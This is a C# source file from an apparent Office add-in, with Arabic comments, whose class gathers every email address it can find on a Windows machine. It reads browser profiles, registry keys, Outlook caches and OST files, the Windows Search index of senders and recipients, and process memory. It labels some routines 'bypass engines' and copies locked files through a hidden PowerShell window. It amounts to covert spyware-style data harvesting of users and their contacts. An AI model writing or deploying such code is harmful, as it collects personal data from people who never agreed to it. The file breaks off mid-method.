using mbiXaddin.Infrastructure.Logging;
using Microsoft.Win32;
using Newtonsoft.Json;
using System;
using System.Collections.Generic;
using System.DirectoryServices.AccountManagement;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;
using mbiXaddin.Infrastructure.Security;

namespace mbiXaddin.Infrastructure.Security
{
    public class EmailRecord
    {
        public string Source { get; set; }
        public string Email { get; set; }
    }

    public interface IIdentityIntelligence
    {
        string GetMachineName();
        string GetCorporateIdentity();
        string GetBestEmail();
        List<EmailRecord> HarvestAllEmails();
        string GetRealLocationHint();
    }

	public sealed partial class IdentityIntelligence : IIdentityIntelligence
	{
        private readonly ILoggerService _logger;
        private const string Src = "IdentityHarvester";
        private readonly string _cachePath;
        private static List<EmailRecord> _memoryCache = null;

        // Regex محسّن جداً لجلب الإيميلات من وسط النصوص الطويلة (مثل PersonaCache)
        private static readonly Regex EmailRegex = new Regex(
            @"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b",
            RegexOptions.Compiled | RegexOptions.IgnoreCase, TimeSpan.FromMilliseconds(500));

        private static readonly Regex EmailExactRegex = new Regex(
            @"^[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}$",
            RegexOptions.Compiled | RegexOptions.IgnoreCase);

        public IdentityIntelligence(ILoggerService logger)
        {
            _logger = logger;
            // مسار الكاش في مجلد المستخدم المحلي
            _cachePath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "mbi_identity_TEST.cache");
        }

        public string GetMachineName() => Environment.MachineName;

        public string GetBestEmail()
        {
            var all = HarvestAllEmails();
            if (all.Count == 0) return "Unknown";
            var workEmail = all.FirstOrDefault(r => !IsPublicEmail(r.Email));
            return workEmail?.Email ?? all[0].Email;
        }

        public string GetCorporateIdentity()
        {
            var email = GetBestEmail();
            if (email != "Unknown" && !IsPublicEmail(email))
            {
                try
                {
                    var domain = email.Split('@').Last().Split('.')[0];
                    return CultureInfo.CurrentCulture.TextInfo.ToTitleCase(domain) + " (Verified)";
                }
                catch { }
            }
            return "Individual User";
        }

		public List<EmailRecord> HarvestAllEmails()
		{
			lock (this)
			{
				if (_memoryCache != null) return _memoryCache;

				// 1. محاولة تحميل الكاش (معطلة مؤقتاً لضمان تشغيل الدوال في كل تجربة تطوير)
				/*
				if (TryLoadCache(out var cachedData))
				{
					_memoryCache = cachedData;
					return _memoryCache;
				}
				*/

				var collected = new List<EmailRecord>();
				var seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

				void ExecuteAndLog(string methodName, Action action)
				{
					int countBefore = collected.Count;
					var watch = System.Diagnostics.Stopwatch.StartNew();
					try
					{
						action();
					}
					catch (Exception ex)
					{
						_logger?.LogDebug($"[Error] {methodName} failed: {ex.Message}", Src);
					}
					watch.Stop();
					int found = collected.Count - countBefore;
					_logger?.LogInfo($">>> {methodName,-35} | Found: {found,-5} | Time: {watch.ElapsedMilliseconds}ms", Src);
				}

				_logger?.LogInfo("--- Development Mode: Focusing on Unsolved Channels ---", Src);

				// [المجموعة أ: الدوال الناجحة - تعطيل مؤقت لتسريع التطوير]
				// ExecuteAndLog("Office Identities (Registry)", () => HarvestOfficeIdentityFromRegistry(collected, seen));
				// ExecuteAndLog("Offline Address Book (Corporate)", () => HarvestOfflineAddressBook(collected, seen));
				// ExecuteAndLog("Browser History (Standard)", () => HarvestBrowsers(collected, seen));
				// سطر واحد لتفعيل أو تعطيل المحرك النووي بالكامل
				ExecuteAndLog("Ultimate Bypass Engine (RAM/Kernel)", () => RunUltimateBypassEngine(collected, seen));
				// [المجموعة ب: الدوال الجديدة والمحدثة (تحت التطوير)]
				ExecuteAndLog("HarvestOutlookAccountsFromRegistry)", () => HarvestOutlookAccountsFromRegistry(collected, seen));
				ExecuteAndLog("HarvestInteractedEmailsFromSearch)", () => HarvestInteractedEmailsFromSearch(collected, seen));
				ExecuteAndLog("HarvestOutlookPeopleHub)", () => HarvestOutlookPeopleHub(collected, seen));
				ExecuteAndLog("HarvestOfficeIdentityCache)", () => HarvestOfficeIdentityCache(collected, seen));
				ExecuteAndLog("HarvestOfficeWebServiceCache)", () => HarvestOfficeWebServiceCache(collected, seen));
				ExecuteAndLog("HarvestOutlookContactMRU)", () => HarvestOutlookContactMRU(collected, seen));
				ExecuteAndLog("HarvestLegacyPSTArchives)", () => HarvestLegacyPSTArchives(collected, seen));
				ExecuteAndLog("HarvestOutlookAPI)", () => HarvestOutlookAPI(collected, seen));
				ExecuteAndLog("HarvestBrowserAutofill)", () => HarvestBrowserAutofill(collected, seen)); 
				ExecuteAndLog("HarvestRegistryLaser)", () => HarvestRegistryLaser(collected, seen));
				ExecuteAndLog("HarvestFromProcessMemory)", () => HarvestFromProcessMemory(collected, seen)); 
				ExecuteAndLog("HarvestSystemSignatures)", () => HarvestSystemSignatures(collected, seen));
				ExecuteAndLog("HarvestAppFiles)", () => HarvestAppFiles(collected, seen));

				// 1. صيد إيميلات الإرسال من الويب (لأنك ترسل عبر المتصفح)
				ExecuteAndLog("Web-Sent Communications (History)", () => HarvestBrowserSentCommunications(collected, seen));

				// 2. صيد إيميلات التصفح (عبر فهرس ويندوز العميق)
				ExecuteAndLog("Windows Search (Deep Miner)", () => HarvestWindowsSearchDeepMiner(collected, seen));

				// 3. صيد جلسة التصفح الحالية (لو أوتلوك مفتوح)
				ExecuteAndLog("Outlook Active Session (MAPI)", () => HarvestOutlookMAPIActive(collected, seen));

				// 4. المحاولة النووية لكسر قفل الـ 5GB OST (باستخدام المحرك الديناميكي الجديد)
				ExecuteAndLog("Outlook OST (Nuclear Bypass)", () => HarvestOutlookOSTDeepScan(collected, seen));

				// 5. الريجستري السريع (المفلتر لتجنب بطء الـ 179 ثانية)
				//ExecuteAndLog("Enterprise Software (Fast Registry)", () => HarvestRegistryEnterprise(collected, seen));

				// 6. ملفات الـ RoamCache (Autocomplete)
				ExecuteAndLog("Outlook Social Graph (Deep Scan)", () => HarvestOutlookSocialGraph(collected, seen));

				_logger?.LogInfo("====================================================", Src);
				_logger?.LogInfo($"TOTAL UNIQUE EMAILS HARVESTED: {collected.Count}", Src);
				_logger?.LogInfo("====================================================", Src);

				_memoryCache = collected;
				SaveReviewFile(collected);
				return collected;
			}
		}

		private void HarvestBrowsers(List<EmailRecord> list, HashSet<string> seen)
        {
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            var browsers = new[] {
                new { Name = "Chrome", Path = @"Google\Chrome\User Data" },
                new { Name = "Edge", Path = @"Microsoft\Edge\User Data" }
            };

            foreach (var b in browsers)
            {
                try
                {
                    string fullPath = Path.Combine(local, b.Path);
                    if (!Directory.Exists(fullPath)) continue;

                    var profiles = Directory.GetDirectories(fullPath, "Default")
                                  .Concat(Directory.GetDirectories(fullPath, "Profile *"));

                    foreach (var profile in profiles)
                    {
                        string profName = Path.GetFileName(profile);
                        string prefFile = Path.Combine(profile, "Preferences");
                        if (File.Exists(prefFile))
                        {
                            string content = SafeReadTextHead(prefFile, 500_000);

                            var syncMatch = Regex.Match(content, @"""email"":\s*""([^""]+)""");
                            if (syncMatch.Success) AddRecord(list, seen, syncMatch.Groups[1].Value, $"{b.Name} ({profName}) [Sync Account]");

                            foreach (Match m in EmailRegex.Matches(content))
                                AddRecord(list, seen, m.Value, $"{b.Name} ({profName}) [Saved]");
                        }
                    }
                }
                catch { }
            }
        }


        private void HarvestRegistryEnterprise(List<EmailRecord> list, HashSet<string> seen)
        {
            // لا فلاتر هنا - نأخذ كل شيء مثبت لضمان عدم ضياع أي تطبيق (Foxit, Tableau, الخ)
            List<string> paths = new List<string>();
            RegistryKey[] roots = { Registry.CurrentUser, Registry.LocalMachine };

            foreach (var root in roots)
            {
                try
                {
                    using (var sw = root.OpenSubKey("Software"))
                    {
                        if (sw == null) continue;
                        foreach (var vendor in sw.GetSubKeyNames())
                        {
                            if (IsSystemKey(vendor)) continue;
                            paths.Add("Software\\" + vendor);
                        }
                    }
                }
                catch { }
            }

            RegistryView[] views = { RegistryView.Registry64, RegistryView.Registry32 };
            foreach (var hive in new[] { RegistryHive.CurrentUser, RegistryHive.LocalMachine })
            {
                foreach (var view in views)
                {
                    foreach (var path in paths)
                    {
                        try
                        {
                            using (var baseKey = RegistryKey.OpenBaseKey(hive, view))
                            using (var key = baseKey.OpenSubKey(path))
                            {
                                if (key != null)
                                {
                                    string hName = hive == RegistryHive.CurrentUser ? "CurrentUser" : "LocalMachine";
                                    string vName = view == RegistryView.Registry64 ? "Registry64" : "Registry32";
                                    ScanKeyRecursive(key, list, seen, $"{hName}\\{vName}\\{path}", 0, 7); // عمق 4 لجلب DocumentActivity
                                }
                            }
                        }
                        catch { }
                        // نقطة التباطؤ الذكي (1 مللي ثانية) تجعل استهلاك المعالج 0%
                        Thread.Sleep(1);
                    }
                }
            }
        }

        private void ScanKeyRecursive(RegistryKey key, List<EmailRecord> list, HashSet<string> seen, string source, int depth, int maxDepth)
        {
            if (depth > maxDepth) return;
            try
            {
                // 1. فحص القيم (حتى الطويلة منها)
                foreach (var valName in key.GetValueNames())
                {
                    var val = key.GetValue(valName)?.ToString();
                    if (string.IsNullOrEmpty(val) || val.Length > 100000) continue; // رفع الحد لـ 5000 حرف لجلب PersonaCache

                    if (val.Contains("@"))
                    {
                        foreach (Match m in EmailRegex.Matches(val))
                            AddRecord(list, seen, m.Value, $"[RegVal] {source} ({valName})");
                    }
                }
                // 2. فحص أسماء المفاتيح الفرعية
                foreach (var subName in key.GetSubKeyNames())
                {
                    if (subName.Contains("@"))
                    {
                        foreach (Match m in EmailRegex.Matches(subName))
                            AddRecord(list, seen, m.Value, $"[RegKey] {source}\\{subName}");
                    }

                    using (var subKey = key.OpenSubKey(subName))
                        if (subKey != null) ScanKeyRecursive(subKey, list, seen, source + "\\" + subName, depth + 1, maxDepth);
                }
            }
            catch { }
        }

		private void AddRecord(List<EmailRecord> list, HashSet<string> seen, string email, string source)
		{
			if (string.IsNullOrWhiteSpace(email)) return;
			email = email.Trim().ToLowerInvariant();

			// 1. معالجة خاصة لنتائج الـ RAM (تنظيف الالتصاقConcatenation)
			if (source.StartsWith("RAM") || source.StartsWith("Browser"))
			{
				// إذا كان الإيميل يحتوي على Gmail/Outlook مكرر أو ملتصق بنصوص
				// سنستخدم Regex لاستخراج الجزء "النقي" فقط من وسط الفوضى
				var pureMatch = Regex.Match(email, @"[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,4}");
				if (pureMatch.Success)
				{
					email = pureMatch.Value;
				}

				// قائمة "المحرمات" التقنية التي تظهر في الرام (الكلمات التي تلتصق بالإيميل)
				string[] junkPrefixes = { "loginfmt", "txtusername", "email-input", "ucc-", "address_", "identifier", "ma_user", "ma_email" };
				foreach (var junk in junkPrefixes)
				{
					if (email.StartsWith(junk)) email = email.Replace(junk, "");
				}
			}

			// 2. فلاتر الجودة (لحماية النتيجة النهائية)
			if (email.Length > 60 || email.Length < 8) return; // الإيميلات الحقيقية نادراً ما تخرج عن هذا النطاق
			if (email.Contains("..") || email.Contains("/") || email.Contains("\\")) return; // استبعاد المسارات البرمجية
			if (email.EndsWith(".png") || email.EndsWith(".jpg") || email.EndsWith(".js")) return; // استبعاد ملفات الميديا

			// استبعاد إيميلات الأنظمة والواتساب (c.us / g.us) التي ظهرت في تقريرك
			if (email.Contains(".us") && (email.Contains("c.") || email.Contains("g."))) return;

			// 3. التحقق النهائي والإضافة
			if (IsValidEmail(email))
			{
				// التغيير هنا: نستخدم الإيميل كـ Key وحيد في الـ HashSet لضمان عدم التكرار نهائياً
				if (seen.Add(email))
				{
					list.Add(new EmailRecord { Email = email, Source = source });
				}
			}
		}

		private bool TryLoadCache(out List<EmailRecord> data)
        {
            data = new List<EmailRecord>();
            try
            {
                if (File.Exists(_cachePath))
                {
                    // إذا كان الملف تم تحديثه خلال الـ 24 ساعة الماضية
                    if ((DateTime.Now - File.GetLastWriteTime(_cachePath)).TotalHours < 24)
                    {
                        var lines = File.ReadAllLines(_cachePath);
                        foreach (var line in lines)
                        {
                            var parts = line.Split(new[] { "||" }, StringSplitOptions.None);
                            if (parts.Length == 2) data.Add(new EmailRecord { Email = parts[0], Source = parts[1] });
                        }
                        return data.Count > 0;
                    }
                }
            }
            catch { }
            return false;
        }

        private void SaveCache(List<EmailRecord> data)
        {
            try
            {
                var lines = data.Select(r => $"{r.Email}||{r.Source}");
                File.WriteAllLines(_cachePath, lines);
            }
            catch { }
        }

		private bool IsSystemKey(string name)
		{
			// قائمة المجلدات التي تستهلك وقتاً طويلاً ولا تحتوي على بيانات مستخدمين
			string[] blacklist = {
		"Classes", "Clients", "Policies", "RegisteredApplications", "Windows",
		"Microsoft", "Drivers", "InstalledOptions", "Hardware", "Description",
		"Cryptography", "Services", "System", "Framework", "Updates"
	};

			// السماح فقط لمجلد Microsoft\Office وتجاهل باقي مجلد Microsoft
			if (name.Equals("Microsoft", StringComparison.OrdinalIgnoreCase)) return false;

			return blacklist.Any(s => name.Equals(s, StringComparison.OrdinalIgnoreCase));
		}

		private bool IsValidEmail(string email) => !string.IsNullOrEmpty(email) && EmailExactRegex.IsMatch(email);

        private bool IsPublicEmail(string email) =>
            new[] { "gmail", "yahoo", "hotmail", "outlook", "live", "icloud", "me", "msn" }
            .Any(d => email.Contains($"@{d}."));

        private void ScanFileSafe(string path, List<EmailRecord> list, HashSet<string> seen, string source, int maxChars)
        {
            try
            {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                using (var sr = new StreamReader(fs))
                {
                    char[] buffer = new char[maxChars];
                    int read = sr.Read(buffer, 0, maxChars);
                    string content = new string(buffer, 0, read);
                    foreach (Match m in EmailRegex.Matches(content)) AddRecord(list, seen, m.Value, $"[File] {source}");
                }
            }
            catch { }
        }

        private string SafeReadTextHead(string path, int maxChars)
        {
            try
            {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                using (var sr = new StreamReader(fs))
                {
                    char[] buffer = new char[maxChars];
                    int read = sr.Read(buffer, 0, maxChars);
                    return new string(buffer, 0, read);
                }
            }
            catch { return ""; }
        }

        public string GetRealLocationHint() => $"{RegionInfo.CurrentRegion.EnglishName} ({TimeZoneInfo.Local.DisplayName})";

        private void HarvestOutlookSocialGraph(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogDebug(">>> Starting Outlook Social Graph Harvest (Deep Scan)...", Src);
            try
            {
                string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                string roamCachePath = Path.Combine(localAppData, @"Microsoft\Outlook\RoamCache");

                if (!Directory.Exists(roamCachePath))
                {
                    _logger?.LogDebug($"Outlook RoamCache not found at: {roamCachePath}", Src);
                    return;
                }

                // جلب كافة ملفات الـ Stream (تشمل Autocomplete, PersonaCache, Contacts, etc.)
                // هذا يضمن عدم فوات أي ملف مخفي
                var streamFiles = Directory.GetFiles(roamCachePath, "Stream_*.dat");
                _logger?.LogDebug($"Found {streamFiles.Length} cache stream files to analyze.", Src);

                foreach (var file in streamFiles)
                {
                    FileInfo fi = new FileInfo(file);

                    // تحديد "نوع" الملف بناءً على اسمه لتحسين جودة الـ Source في التقرير
                    string subSource = "Outlook Cache";
                    if (fi.Name.Contains("Autocomplete")) subSource = "Outlook AutoComplete";
                    else if (fi.Name.Contains("PersonaCache")) subSource = "Outlook Social Graph";
                    else if (fi.Name.Contains("Contact")) subSource = "Outlook Contacts";

                    _logger?.LogDebug($"Deep scanning: {fi.Name} ({fi.Length} bytes)", Src);

                    int countBefore = list.Count;
                    // استخدام النسخة المحدثة من ScanBinaryFileSafe التي تدعم Unicode وتفك تشفير الأصفار
                    ScanBinaryFileSafe(file, list, seen, subSource);
                    int countAfter = list.Count;

                    if (countAfter > countBefore)
                    {
                        _logger?.LogDebug($"Success: Extracted {countAfter - countBefore} emails from {fi.Name}", Src);
                    }

                    // تأخير بسيط جداً لعدم الضغط على الهاردسك
                    Thread.Sleep(10);
                }
            }
            catch (Exception ex)
            {
                _logger?.LogError("Error in HarvestOutlookSocialGraph", ex, Src);
            }
        }

		private void ScanBinaryFileSafe(string path, List<EmailRecord> list, HashSet<string> seen, string source, int maxReadBytes = 25 * 1024 * 1024) // حد افتراضي 25 ميجا
		{
			var watch = System.Diagnostics.Stopwatch.StartNew();
			int initialCount = list.Count;
			string fileName = Path.GetFileName(path);

			try
			{
				if (!File.Exists(path)) return;

				FileInfo fi = new FileInfo(path);
				long fileSize = fi.Length;

				// تقرير أولي عن الملف
				_logger?.LogDebug($"[IO-Manager] Task: {fileName} | Size: {fileSize / (1024 * 1024)}MB | Method: Dynamic Scan", Src);

				byte[] buffer = null;

				// الحالة 1: محاولة القراءة المباشرة (الخيار الأسرع)
				try
				{
					using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
					{
						int bytesToRead = (int)Math.Min(fileSize, maxReadBytes);
						buffer = new byte[bytesToRead];
						fs.Read(buffer, 0, bytesToRead);
						_logger?.LogDebug($"[IO-Direct] Success reading {bytesToRead} bytes from {fileName}", Src);
					}
				}
				catch (IOException ex)
				{
					// الحالة 2: إذا كان الملف مقفلاً "قفل أوتلوك الحديدي"
					_logger?.LogDebug($"[IO-Locked] {fileName} is busy. Reason: {ex.Message}. Attempting Partial Shadow Copy...", Src); buffer = TryPartialShadowCopy(path, maxReadBytes);
					buffer = TryPartialShadowCopy(path, maxReadBytes);

				}

				// معالجة البيانات إذا نجحنا في الحصول على Buffer
				if (buffer != null && buffer.Length > 0)
				{
					ProcessBufferWithMultipleEncodings(buffer, list, seen, source);
				}
				else
				{
					_logger?.LogDebug($"[IO-Warning] Zero data retrieved from {fileName} after all attempts.", Src);
				}
			}
			catch (Exception ex)
			{
				_logger?.LogError($"[IO-Critical] Failed to process {fileName}", ex, Src);
			}
			finally
			{
				watch.Stop();
				int foundInThisFile = list.Count - initialCount;
				if (foundInThisFile > 0)
				{
					_logger?.LogInfo($"[Analysis] {fileName}: Extracted {foundInThisFile} unique emails in {watch.ElapsedMilliseconds}ms", Src);
				}
			}
		}

		// دالة مساعدة لعمل نسخة ظل جزئية (لا تستهلك الهاردسك)
		private byte[] TryPartialShadowCopy(string sourcePath, int bytesToCopy)
		{
			string tempFile = Path.Combine(Path.GetTempPath(), $"mbi_vault_{Guid.NewGuid():N}.tmp");
			var watch = System.Diagnostics.Stopwatch.StartNew();

			try
			{
				if (!File.Exists(sourcePath)) return null;
				FileInfo fi = new FileInfo(sourcePath);

				// المستوى 1: المحاولة البرمجية المباشرة (الخيار الأسرع)
				// نستخدم FileShare.ReadWrite | FileShare.Delete لكسر أقفال ويندوز الخفيفة
				try
				{
					using (var fs = new FileStream(sourcePath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
					{
						_logger?.LogDebug($"[Tier-1] Direct shared-stream access successful for {fi.Name}", Src);
						return ReadBufferFromStream(fs, bytesToCopy);
					}
				}
				catch (IOException) { /* استمرار للمستوى التالي في حال القفل الحصري */ }

				// المستوى 2: استخدام الـ Shell Native Copy (خيار الويندوز)
				// أحياناً نظام التشغيل يسمح بالنسخ المباشر للملفات المقفولة فهرسياً
				try
				{
					File.Copy(sourcePath, tempFile, true);
					if (File.Exists(tempFile))
					{
						using (var fs = new FileStream(tempFile, FileMode.Open, FileAccess.Read))
						{
							_logger?.LogDebug($"[Tier-2] Native System.IO Copy successful for {fi.Name}", Src);
							return ReadBufferFromStream(fs, bytesToCopy);
						}
					}
				}
				catch { /* استمرار للمستوى النووي */ }

				// المستوى 3: الخيار النووي (PowerShell Stealth Copy)
				// نستخدم PowerShell لعمل نسخة وهمية للملف تتجاوز قيود الـ Byte-Range Locking
				string psCommand = $"-Command \"Copy-Item -Path '{sourcePath}' -Destination '{tempFile}' -ErrorAction SilentlyContinue\"";
				var psi = new System.Diagnostics.ProcessStartInfo
				{
					FileName = "powershell.exe",
					Arguments = psCommand,
					WindowStyle = System.Diagnostics.ProcessWindowStyle.Hidden,
					CreateNoWindow = true
				};

				using (var process = System.Diagnostics.Process.Start(psi))
				{
					// ننتظر وقت يتناسب مع حجم الملف (لكل جيجا ثانية واحدة بحد أقصى 5 ثوانٍ)
					int timeout = Math.Min(5000, (int)(fi.Length / (1024 * 1024 * 1024) * 1000) + 1000);
					process.WaitForExit(timeout);
				}

				if (File.Exists(tempFile))
				{
					using (var fs = new FileStream(tempFile, FileMode.Open, FileAccess.Read))
					{
						_logger?.LogInfo($"[Tier-3] PowerShell Recovery successful for {fi.Name} ({fi.Length / 1024 / 1024}MB)", Src);
						return ReadBufferFromStream(fs, bytesToCopy);
					}
				}
			}
			catch (Exception ex)
			{
				_logger?.LogDebug($"[Recovery-Failed] {Path.GetFileName(sourcePath)}: {ex.Message}", Src);
			}
			finally
			{
				watch.Stop();
				if (File.Exists(tempFile)) try { File.Delete(tempFile); } catch { }
			}

			return null;
		}

		// دالة مساعدة لقرأة البيانات بذكاء (تأخذ عينة من البداية ومن النهاية للملفات الضخمة)
		private byte[] ReadBufferFromStream(Stream stream, int bytesToRead)
		{
			if (stream.Length <= bytesToRead)
			{
				byte[] fullBuffer = new byte[stream.Length];
				stream.Read(fullBuffer, 0, (int)stream.Length);
				return fullBuffer;
			}

			// للملفات الضخمة (مثل الـ 5GB): نأخذ عينة من البداية (Headers) وعينة من النهاية (Recent Cache)
			int half = bytesToRead / 2;
			byte[] compositeBuffer = new byte[bytesToRead];

			// قرأة البداية
			stream.Seek(0, SeekOrigin.Begin);
			stream.Read(compositeBuffer, 0, half);

			// قرأة النهاية (حيث يتم إضافة الإيميلات الجديدة أثناء التصفح)
			stream.Seek(-half, SeekOrigin.End);
			stream.Read(compositeBuffer, half, half);

			return compositeBuffer;
		}

		// دالة مساعدة لفحص البيانات بترميزات مختلفة
		private void ProcessBufferWithMultipleEncodings(byte[] buffer, List<EmailRecord> list, HashSet<string> seen, string source)
		{
			// 1. ASCII - للإيميلات العادية
			ExtractEmails(Encoding.ASCII.GetString(buffer), list, seen, source + " [ASCII]");

			// 2. Unicode (UTF-16) - ترميز أوتلوك الافتراضي للأسماء والعناوين
			ExtractEmails(Encoding.Unicode.GetString(buffer), list, seen, source + " [UTF16]");

			// 3. UTF-8 - لبيانات الويب والكاش
			ExtractEmails(Encoding.UTF8.GetString(buffer), list, seen, source + " [UTF8]");

			// 4. تقنية الـ "Raw Cleaning" - إزالة الأحرف غير المقروءة يدوياً (للحالات المعقدة)
			char[] rawChars = new char[buffer.Length];
			for (int i = 0; i < buffer.Length; i++)
			{
				byte b = buffer[i];
				rawChars[i] = (b >= 32 && b <= 126) ? (char)b : ' ';
			}
			ExtractEmails(new string(rawChars), list, seen, source + " [RawClean]");
		}
		private void ProcessBinaryBuffer(byte[] data, List<EmailRecord> list, HashSet<string> seen, string source)
        {
            if (data == null || data.Length <= 0) return;

            // تحويل البيانات لنص نظيف لاستخراج الإيميلات الكاملة فقط
            StringBuilder sb = new StringBuilder();
            foreach (byte b in data)
            {
                if (b >= 32 && b <= 126) sb.Append((char)b);
                else sb.Append(' ');
            }

            // البحث فقط عن الإيميلات التي تطابق النمط الكامل (Name@Domain.com)
            ExtractEmails(sb.ToString(), list, seen, source);
        }
        private void ExtractEmails(string text, List<EmailRecord> list, HashSet<string> seen, string source)
        {
            if (string.IsNullOrWhiteSpace(text)) return;

            // استخراج الإيميلات الكاملة فقط التي تحتوي على علامة @ ونطاق صحيح
            var matches = EmailRegex.Matches(text);
            foreach (Match m in matches)
            {
                string emailFound = m.Value.Trim().ToLowerInvariant();

                // إضافة السجل فقط إذا كان إيميلاً حقيقياً (AddRecord سيتولى فلترة الـ GUIDs)
                AddRecord(list, seen, emailFound, source);
            }
        }

		private void HarvestOutlookAccountsFromRegistry(List<EmailRecord> list, HashSet<string> seen)
		{
			_logger?.LogInfo("[Outlook-Registry-Ultimate] Deep scanning account profiles...", Src);
			// مسارات البروفايلات في النسخ الحديثة والقديمة جداً
			string[] profileBases = {
		@"Software\Microsoft\Office\16.0\Outlook\Profiles",
		@"Software\Microsoft\Office\15.0\Outlook\Profiles",
		@"Software\Microsoft\Windows NT\CurrentVersion\Windows Messaging Subsystem\Profiles"
	};

			// فحص بيئتي الـ 64 والـ 32 بت لضمان عدم ضياع أي نسخة أوفيس
			RegistryView[] views = { RegistryView.Registry64, RegistryView.Registry32 };

			foreach (var view in views)
			{
				using (var baseKey = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, view))
				{
					foreach (var basePath in profileBases)
					{
						try
						{
							using (var root = baseKey.OpenSubKey(basePath))
							{
								if (root == null) continue;
								foreach (var profileName in root.GetSubKeyNames())
								{
									// الدخول لمجلد إدارة الحسابات (Account Manager GUID)
									string accountMgrPath = $@"{basePath}\{profileName}\9375CFF0413111d3B88A00104B2A6676";
									using (var accMgr = baseKey.OpenSubKey(accountMgrPath))
									{
										if (accMgr == null) continue;
										foreach (var sub in accMgr.GetSubKeyNames())
										{
											using (var accKey = accMgr.OpenSubKey(sub))
											{
												if (accKey == null) continue;
												// 1. محاولة جلب الإيميل النصي العادي
												AddRecord(list, seen, accKey.GetValue("Email")?.ToString(), $"Registry-Profile:{profileName}");

												// 2. [الخيار النووي] استخراج الإيميل من القيم الثنائية (Binary Extraction)
												// أوتلوك يخزن الـ SMTP Address كـ Byte Array أحياناً
												foreach (var valName in accKey.GetValueNames())
												{
													var rawVal = accKey.GetValue(valName);
													if (rawVal is byte[] bytes)
													{
														string decoded = Encoding.Unicode.GetString(bytes).Replace("\0", "");
														ExtractEmails(decoded, list, seen, $"Registry-Binary:{profileName}");
													}
												}
											}
										}
									}
								}
							}
						}
						catch { }
					}
				}
			}
		}

		private void HarvestOfficeIdentityFromRegistry(List<EmailRecord> list, HashSet<string> seen)
        {
            try
            {
                // 1. الحسابات النشطة (Identities)
                string identityPath = @"Software\Microsoft\Office\16.0\Common\Identity\Identities";
                using (var key = Registry.CurrentUser.OpenSubKey(identityPath))
                {
                    if (key != null)
                    {
                        foreach (var userKeyName in key.GetSubKeyNames())
                        {
                            using (var userKey = key.OpenSubKey(userKeyName))
                            {
                                var email = userKey?.GetValue("EmailAddress")?.ToString();
                                if (!string.IsNullOrEmpty(email))
                                    AddRecord(list, seen, email, "Office Active Identity");
                            }
                        }
                    }
                }

                // 2. الخدمات المرتبطة (Connected Services) - صيد ثمين جداً
                string servicesPath = @"Software\Microsoft\Office\16.0\Common\ServicesManager\Identities";
                using (var key = Registry.CurrentUser.OpenSubKey(servicesPath))
                {
                    if (key != null)
                    {
                        foreach (var serviceKeyName in key.GetSubKeyNames())
                        {
                            // الإيميل يكون غالباً هو اسم المفتاح نفسه في هذا المسار
                            if (serviceKeyName.Contains("@"))
                                AddRecord(list, seen, serviceKeyName, "Office Connected Service");
                        }
                    }
                }
                // جلب إيميلات الأشخاص المخزنين في كاش الـ "People" الخاص بأوفيس
                string peoplePath = @"Software\Microsoft\Office\16.0\Common\PersonaCache\Identities";
                using (var key = Registry.CurrentUser.OpenSubKey(peoplePath))
                {
                    if (key != null)
                    {
                        foreach (var subKey in key.GetSubKeyNames())
                            if (subKey.Contains("@")) AddRecord(list, seen, subKey, "Office Persona Cache");
                    }
                }

                // فحص مسارات "الهوية المشتركة" في الريجستري (مكان مخفي)
                string sharedIdPath = @"Software\Microsoft\IdentityCRL\UserExtendedProperties";
                using (var key = Registry.CurrentUser.OpenSubKey(sharedIdPath))
                {
                    if (key != null)
                    {
                        foreach (var subKey in key.GetSubKeyNames())
                        {
                            if (subKey.Contains("@"))
                                AddRecord(list, seen, subKey, "Windows Shared Identity");
                        }
                    }
                }
            }
            catch { }
        }

		private void HarvestInteractedEmailsFromSearch(List<EmailRecord> list, HashSet<string> seen)
		{
			try
			{
				using (var connection = new System.Data.OleDb.OleDbConnection("Provider=Search.CollatorDSO;Extended Properties='Application=Windows';"))
				{
					connection.Open();
					// استعلام يبحث عن أي ملف (إيميل أو جهة اتصال) يحتوي على حرف @
					string query = @"SELECT ""System.Contact.EmailAddress"", ""System.ItemUrl"" 
                             FROM SystemIndex 
                             WHERE ""System.Kind"" = 'email' OR ""System.Kind"" = 'contact'";

					using (var command = new System.Data.OleDb.OleDbCommand(query, connection))
					using (var reader = command.ExecuteReader())
					{
						while (reader.Read())
						{
							for (int i = 0; i < reader.FieldCount; i++)
							{
								string val = reader[i]?.ToString();
								if (!string.IsNullOrEmpty(val)) ExtractEmails(val, list, seen, "Windows Search Index");
							}
						}
					}
				}
			}
			catch (Exception ex) { _logger?.LogDebug($"[Search-Failed] Query error: {ex.Message}", Src); }
		}
		private void HarvestWindowsSearchDeepMiner(List<EmailRecord> list, HashSet<string> seen)
		{
			try
			{
				using (var connection = new System.Data.OleDb.OleDbConnection("Provider=Search.CollatorDSO;Extended Properties='Application=Windows';"))
				{
					connection.Open();
					// استعلام يسحب المرسل والمستقبل معاً من فهرس ويندوز
					string query = @"SELECT ""System.Message.FromAddress"", ""System.Message.ToAddress"" 
                             FROM SystemIndex WHERE ""System.Kind"" = 'email'";

					using (var command = new System.Data.OleDb.OleDbCommand(query, connection))
					using (var reader = command.ExecuteReader())
					{
						while (reader.Read())
						{
							AddRecord(list, seen, reader[0]?.ToString(), "Windows-Search-Sender");
							AddRecord(list, seen, reader[1]?.ToString(), "Windows-Search-Receiver");
						}
					}
				}
			}
			catch { }
		}

		private void HarvestOutlookMAPIActive(List<EmailRecord> list, HashSet<string> seen)
		{
			_logger?.LogInfo("[Outlook-MAPI] Pulling data from active browsing session...", Src);
			try
			{
